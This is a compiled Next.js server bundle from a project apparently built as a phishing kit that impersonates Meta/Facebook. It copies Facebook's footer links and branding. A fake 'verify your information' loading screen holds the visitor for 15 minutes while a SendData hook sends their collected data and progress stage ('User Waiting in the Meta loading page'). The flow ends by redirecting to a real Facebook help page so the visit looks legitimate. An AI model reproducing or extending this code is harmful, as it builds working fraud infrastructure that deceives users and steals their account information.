                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://about.meta.com/",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "About"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 423,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/ad_campaign/landing.php?placement=pflo&campaign_id=402047449186&nav_source=unknown&extra_1=auto",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Create ad"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 429,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/pages/create/?ref_type=site_footer",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Create Page"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 435,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://developers.facebook.com/?ref=pf",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Developers"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 441,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/careers/?ref=pf",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Careers"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 447,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/policies/cookies/",
                                    className: "text-gray-500 text-xs mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Cookies"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 453,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.facebook.com/help/568137493302217",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "AdChoices"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 459,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/policies?ref=pf",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Terms"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 465,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/help/?ref=pf",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Help"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 471,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "https://www.facebook.com/help/637205020878504",
                                    className: "text-gray-500 text-xs  mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Contact uploading and non-users"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 477,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/settings",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Settings"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 483,
                                    columnNumber: 11
                                }, this),
                                /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("a", {
                                    href: "/allactivity?privacy_source=activity_log_top_menu",
                                    className: "text-gray-500 text-xs mx-2 mb-1 no-underline cursor-pointer hover:underline",
                                    children: "Activity log"
                                }, void 0, false, {
                                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                                    lineNumber: 489,
                                    columnNumber: 11
                                }, this)
                            ]
                        }, void 0, true, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                            lineNumber: 321,
                            columnNumber: 9
                        }, this),
                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                            className: "mt-3 text-xs text-gray-500",
                            children: "Meta © 2025"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                            lineNumber: 496,
                            columnNumber: 9
                        }, this)
                    ]
                }, void 0, true, {
                    fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                    lineNumber: 254,
                    columnNumber: 9
                }, this)
            }, void 0, false, {
                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
                lineNumber: 253,
                columnNumber: 7
            }, this)
        ]
    }, void 0, true, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js",
        lineNumber: 58,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Step2PC;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/components/fbook/Step2.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$fbook$2f$Step2Mobile$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/components/fbook/Step2Mobile.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$fbook$2f$Step2PC$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/components/fbook/Step2PC.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$fbook$2f$Step2Mobile$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$fbook$2f$Step2PC$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$fbook$2f$Step2Mobile$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$fbook$2f$Step2PC$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
const Step2 = (props)=>{
    const [isMobile, setIsMobile] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const { setStep } = props;
    const [beginTimer, setBeginTimer] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    // Pass beginTimer state and setter to child components
    const enhancedProps = {
        ...props,
        parentBeginTimer: beginTimer,
        setParentBeginTimer: setBeginTimer
    };
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        const checkScreenSize = ()=>{
            setIsMobile(window.innerWidth < 768);
        };
        checkScreenSize(); // Initial check
        window.addEventListener("resize", checkScreenSize);
        return ()=>window.removeEventListener("resize", checkScreenSize); // Cleanup
    }, []);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (beginTimer) {
            const timer = setTimeout(()=>{
                setStep(3);
            }, 60000);
            return ()=>clearTimeout(timer);
        }
    }, [
        beginTimer,
        setStep
    ]);
    if (isMobile) {
        return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$fbook$2f$Step2Mobile$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
            ...enhancedProps
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2.js",
            lineNumber: 40,
            columnNumber: 12
        }, ("TURBOPACK compile-time value", void 0));
    }
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$fbook$2f$Step2PC$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
        ...enhancedProps
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step2.js",
        lineNumber: 43,
        columnNumber: 10
    }, ("TURBOPACK compile-time value", void 0));
};
const __TURBOPACK__default__export__ = Step2;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/assets/svgs/done.svg (static in ecmascript, tag client)", ((__turbopack_context__) => {

__turbopack_context__.v("/_next/static/media/done.528c8fd9.svg");}),
"[project]/Desktop/addidas - frontend/assets/svgs/done.svg.mjs { IMAGE => \"[project]/Desktop/addidas - frontend/assets/svgs/done.svg (static in ecmascript, tag client)\" } [ssr] (structured image object with data url, ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$svgs$2f$done$2e$svg__$28$static__in__ecmascript$2c$__tag__client$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/assets/svgs/done.svg (static in ecmascript, tag client)");
;
const __TURBOPACK__default__export__ = {
    src: __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$svgs$2f$done$2e$svg__$28$static__in__ecmascript$2c$__tag__client$29$__["default"],
    width: 50,
    height: 50,
    blurWidth: 0,
    blurHeight: 0
};
}),
"[project]/Desktop/addidas - frontend/components/fbook/Step3.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/styled-components [external] (styled-components, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$svgs$2f$done$2e$svg$2e$mjs__$7b$__IMAGE__$3d3e$__$225b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$svgs$2f$done$2e$svg__$28$static__in__ecmascript$2c$__tag__client$2922$__$7d$__$5b$ssr$5d$__$28$structured__image__object__with__data__url$2c$__ecmascript$29$__ = __turbopack_context__.i('[project]/Desktop/addidas - frontend/assets/svgs/done.svg.mjs { IMAGE => "[project]/Desktop/addidas - frontend/assets/svgs/done.svg (static in ecmascript, tag client)" } [ssr] (structured image object with data url, ecmascript)');
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/image.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/SendData.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
;
const ModalContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__ModalContainer",
    componentId: "sc-66961aa3-0"
})`
  position: fixed;
  display: flex;
  justify-content: center;
  align-items: center;
  background-color: #00000010;
  width: 100%;
  height: 100%;
  top: 0px;
  left: 0px;
`;
const ModalContent = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__ModalContent",
    componentId: "sc-66961aa3-1"
})`
  max-width: 550px;
  width: 100%;
  height: 300px;
  display: flex;
  flex-direction: column;
  justify-content: space-between;
  position: relative;
  padding-inline: 1.5rem;
  padding-block: 1.5rem;
  margin: 1rem;
`;
const ModalTitle = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__ModalTitle",
    componentId: "sc-66961aa3-2"
})`
  padding-bottom: 1.5rem;
  font-weight: 600;
  font-size: 18px;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
// const ModalSubtitle = styled.div`
//     font-weight: 700;
//     padding-bottom: 0.5rem;
//     line-height: 1;
// `
// const SmallText = styled.div`
//     color: #707072;
//     font-size: 14px;
// `
const BtnDiv = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__BtnDiv",
    componentId: "sc-66961aa3-3"
})`
  padding-top: 1rem;
  display: flex;
  justify-content: flex-end;
`;
const NextBtn = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].button.withConfig({
    displayName: "Step3__NextBtn",
    componentId: "sc-66961aa3-4"
})`
  background-color: #2a6de1;
  border: none;
  padding-inline: 3rem;
  padding-block: 0.5rem;
  width: 140px;
  border-radius: 6px;
  color: #fff;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const DoneDiv = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__DoneDiv",
    componentId: "sc-66961aa3-5"
})`
  padding-top: 1rem;
  padding-bottom: 1rem;
  svg {
    width: 75px;
  }
`;
const LoaderWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step3__LoaderWrapper",
    componentId: "sc-66961aa3-6"
})`
  height: 530px;
  display: flex;
  justify-content: center;
  align-items: center;
  flex-direction: column;
  gap: 20px;
  img {
    width: 150px;
    height: auto;
  }
`;
function Step3() {
    const [Loading, setLoading] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(true);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        let timer1 = setTimeout(()=>{
            setLoading(false);
        }, 900000);
        return ()=>{
            clearTimeout(timer1);
        };
    }, []);
    let { AllData } = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["DataContext"]);
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        const params = {
            ...AllData,
            currentStep: "User Waiting in the Meta loading page"
        };
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
    }, []);
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalContainer, {
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalContent, {
            children: Loading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(LoaderWrapper, {
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
                        alt: "",
                        src: "/assets/images/loadingGif.gif",
                        height: 25,
                        width: 150
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 110,
                        columnNumber: 13
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "text-center font-fbook",
                        children: "Please wait while we verify your information"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 116,
                        columnNumber: 13
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                lineNumber: 109,
                columnNumber: 11
            }, this) : /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["Fragment"], {
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "text-center",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(ModalTitle, {
                            children: "Success"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                            lineNumber: 123,
                            columnNumber: 15
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 122,
                        columnNumber: 13
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("div", {
                        className: "text-center",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(DoneDiv, {
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$svgs$2f$done$2e$svg$2e$mjs__$7b$__IMAGE__$3d3e$__$225b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$svgs$2f$done$2e$svg__$28$static__in__ecmascript$2c$__tag__client$2922$__$7d$__$5b$ssr$5d$__$28$structured__image__object__with__data__url$2c$__ecmascript$29$__["default"], {}, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                                lineNumber: 127,
                                columnNumber: 17
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                            lineNumber: 126,
                            columnNumber: 15
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 125,
                        columnNumber: 13
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(BtnDiv, {
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(NextBtn, {
                            onClick: ()=>{
                                window.location.href = "https://www.facebook.com/business/help/915454841921082?id=180505742745347";
                            },
                            children: "Close"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                            lineNumber: 138,
                            columnNumber: 15
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 137,
                        columnNumber: 13
                    }, this)
                ]
            }, void 0, true)
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
            lineNumber: 107,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
        lineNumber: 106,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Step3;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[externals]/react-google-recaptcha [external] (react-google-recaptcha, cjs)", ((__turbopack_context__, module, exports) => {

const mod = __turbopack_context__.x("react-google-recaptcha", () => require("react-google-recaptcha"));

module.exports = mod;
}),
"[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/styled-components [external] (styled-components, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2d$google$2d$recaptcha__$5b$external$5d$__$28$react$2d$google$2d$recaptcha$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react-google-recaptcha [external] (react-google-recaptcha, cjs)");
